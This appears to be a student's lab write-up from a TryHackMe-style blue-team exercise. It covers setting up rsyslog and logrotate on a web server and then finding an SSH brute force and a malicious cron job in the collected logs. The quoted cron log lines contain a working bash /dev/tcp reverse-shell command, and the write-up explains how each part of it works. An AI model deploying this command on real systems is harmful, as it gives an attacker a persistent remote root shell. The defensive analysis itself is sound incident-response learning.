# Day 3: Log Collection and Analysis (rsyslog + logrotate)

**Date:** 2026-12-04
**Platform:** TryHackMe
**Room:** _fill in room name_
**Category:** Logging / Blue Team / Incident Response
**Difficulty:** _fill in_

---

## Scenario

I was given a note from a colleague (Perry) about a public-facing GitLab web server (`websrv-02`) that SecOps flagged for unusual activity, possibly someone persistently scanning it. The server was not forwarding logs to the SIEM, so I had to collect the logs manually.

**Analogy:** the server was a shop with security cameras that were recording, but nobody was sending the tapes to the control room. My job was to set up the tape delivery and then watch the footage.

---

## Goal

1. Configure `rsyslog` to write SSH and cron events to their own log files
2. Configure `logrotate` so those logs rotate and stay verifiable
3. Read the logs and find what the attacker did

---

## Part 1: Setting up log collection

### Reading the note

```
cat ~/Desktop/note.txt
```

Key points from the note:
- Look at `/var/log/gitlab/nginx/access.log` for suspicious browser activity
- Log forwarding to **SIEM-02** was never configured (it's commented out in the rsyslog config)
- Logrotate configs live in `/etc/logrotate.d/`

### rsyslog: write SSH logs to their own file

```
nano /etc/rsyslog.d/98-websrv-02-sshd.conf
```

```
$FileCreateMode 0644
:programname, isequal, "sshd" /var/log/websrv-02/rsyslog_sshd.log
```

This tells rsyslog: any message from the program `sshd` goes into `rsyslog_sshd.log`. Then I restarted the service so it loads the rule:

```
sudo systemctl restart rsyslog
```

### Testing the rule

I logged in to myself over SSH to generate a log line:

```
ssh localhost
```

The log then showed my own login, which proved the rule worked:

```
sshd[8393]: Accepted password for damianhall from 127.0.0.1 port 47464 ssh2
```

### The existing cron rule

```
cat /etc/rsyslog.d/99-websrv-02-cron.conf
```

```
$FileCreateMode 0644
:programname, isequal, "CRON" /var/log/websrv-02/rsyslog_cron.log
# Forward Logs to SIEM-02:51514
# *.* @10.10.10.101:51514
```

The last two lines are commented out, which is why nothing reaches the SIEM. Removing the `#` and restarting rsyslog would turn forwarding on.

### logrotate

Hourly rotation, keep 24 files, compress, and a `lastaction` script that saves a SHA-256 hash of each rotated file:

```
/var/log/websrv-02/rsyslog_cron.log {
    hourly
    rotate 24
    compress
    lastaction
        ...sha256sum of each rsyslog_cron.log.N.gz saved to a hashes_DATE file...
    endscript
}
```

**Why hashes matter:** if someone edits a rotated log later, its hash will no longer match. That gives me a way to show the logs weren't tampered with.

I created the matching config for the sshd log and forced a run to test it:

```
sudo nano /etc/logrotate.d/98-websrv-02_sshd.conf
sudo logrotate -f /etc/logrotate.d/98-websrv-02_sshd.conf
```

---

## Part 2: What the logs showed

### Finding 1: SSH brute force

Source IP **34.253.159.159** kept trying the username **`stansimon`**, which does not exist on the server.

```
Dec  4 12:39:02 ip-10-48-141-152 sshd[8459]: Invalid user stansimon from 34.253.159.159 port 43872
Dec  4 12:39:02 ip-10-48-141-152 sshd[8459]: pam_unix(sshd:auth): authentication failure; ... rhost=34.253.159.159
Dec  4 12:39:05 ip-10-48-141-152 sshd[8459]: Failed password for invalid user stansimon from 34.253.159.159 port 43872 ssh2
Dec  4 12:39:11 ip-10-48-141-152 sshd[8459]: Connection closed by invalid user stansimon 34.253.159.159 port 43872 [preauth]
```

Patterns I noticed:
- Each attempt follows the same chain: `Invalid user` → `authentication failure` → `Failed password` → `Connection closed [preauth]`
- Bursts of roughly 15 parallel connections within 1 to 2 seconds
- The bursts repeat **every minute** (12:39, 12:40, 12:41, 12:42), which points to an automated tool
- `kex_exchange_identification ... invalid protocol identifier` errors, which are typical of scanners that don't speak a proper SSH handshake
- No successful login for `stansimon`. The only `Accepted` line is my own test login.

**Note:** this log only starts from when I created the rsyslog rule, so earlier SSH activity is not captured.

### Finding 2: Reverse shell in cron

Every minute, **root** runs the same command:

```
Dec  4 12:15:01 ip-10-48-141-152 CRON[1924]: (root) CMD (/bin/bash -c "/bin/bash -i >& /dev/tcp/34.253.159.159/9999 0>&1")
Dec  4 12:16:01 ip-10-48-141-152 CRON[3517]: (root) CMD (/bin/bash -c "/bin/bash -i >& /dev/tcp/34.253.159.159/9999 0>&1")
Dec  4 12:17:01 ip-10-48-141-152 CRON[3762]: (root) CMD (/bin/bash -c "/bin/bash -i >& /dev/tcp/34.253.159.159/9999 0>&1")
```

What this command does:
- `/bin/bash -i` starts an interactive shell
- `>& /dev/tcp/34.253.159.159/9999` sends the shell's input and output to that IP on port 9999
- `0>&1` ties input to the same connection

In short it's a **reverse shell**: the server calls out to the attacker and hands over a root shell. Running it from cron means it reconnects every minute, so it also acts as **persistence**.

### Finding 3: One attacker, two attacks

Both the SSH brute force and the reverse shell involve **34.253.159.159**. Matching the same IP across two different logs is exactly the kind of connection a SIEM is meant to make.

### Timeline

| Time (Dec 4) | Event |
|--------------|-------|
| 12:15 | First reverse-shell cron run recorded (logging was already catching cron) |
| 12:15 to 12:45+ | Reverse shell cron job fires every minute as root |
| 12:39 onwards | SSH brute force bursts against `stansimon`, once per minute |
| 12:39:11 | My own test login (`damianhall` from 127.0.0.1) |

---

## MITRE ATT&CK mapping

| Behaviour | Technique |
|-----------|-----------|
| Repeated failed SSH logins | T1110 Brute Force |
| Cron job used to keep access | T1053.003 Scheduled Task/Job: Cron |
| `bash -i >& /dev/tcp/...` | T1059.004 Command and Scripting Interpreter: Unix Shell |

---

## What I would do next (real incident)

Preserve evidence first, clean up second:
1. Check where the cron entry lives: `sudo crontab -l -u root`, `/etc/cron.d`, `/etc/crontab`
2. Check for a live connection: `ss -tnp | grep 9999`
3. Report to SecOps with the IP, timeline and log hashes
4. Block `34.253.159.159` at the firewall
5. Only then remove the cron entry, rotate credentials, and investigate how the attacker got root in the first place

---

## Detection rules for my mini-siem

- **Brute force:** alert when one IP produces more than 10 `Failed password` lines in 60 seconds
- **Reverse shell:** alert on any CRON log line containing `/dev/tcp/`
- **Correlation:** if the same IP appears in both the SSH and CRON alerts, raise the severity

---

## Mistakes and fixes

| What happened | Why | Fix |
|---------------|-----|-----|
| `cd desktop` failed | Linux paths are case-sensitive | `cd Desktop` |
| `gedit` said "cannot open display" | I was on a terminal-only session, no GUI | Use `nano` |
| `ls /etc/log/websrv-02/` failed | Wrong path | Logs are in `/var/log/websrv-02/` |

---

## What I learned

1. Logs are only useful if they get collected somewhere and kept intact. Unconfigured forwarding is a real gap.
2. `rsyslog` splits logs by program, and `logrotate` keeps them from growing forever.
3. Hashing rotated logs gives me proof of integrity.
4. One IP showing up in two separate logs ties different attacks together.
5. A cron job that runs `/dev/tcp/` is almost never legitimate.

## Something that confused me

- _fill in one thing_

---

## References

- rsyslog docs: https://www.rsyslog.com/doc/
- MITRE ATT&CK T1110, T1053.003, T1059.004: https://attack.mitre.org/
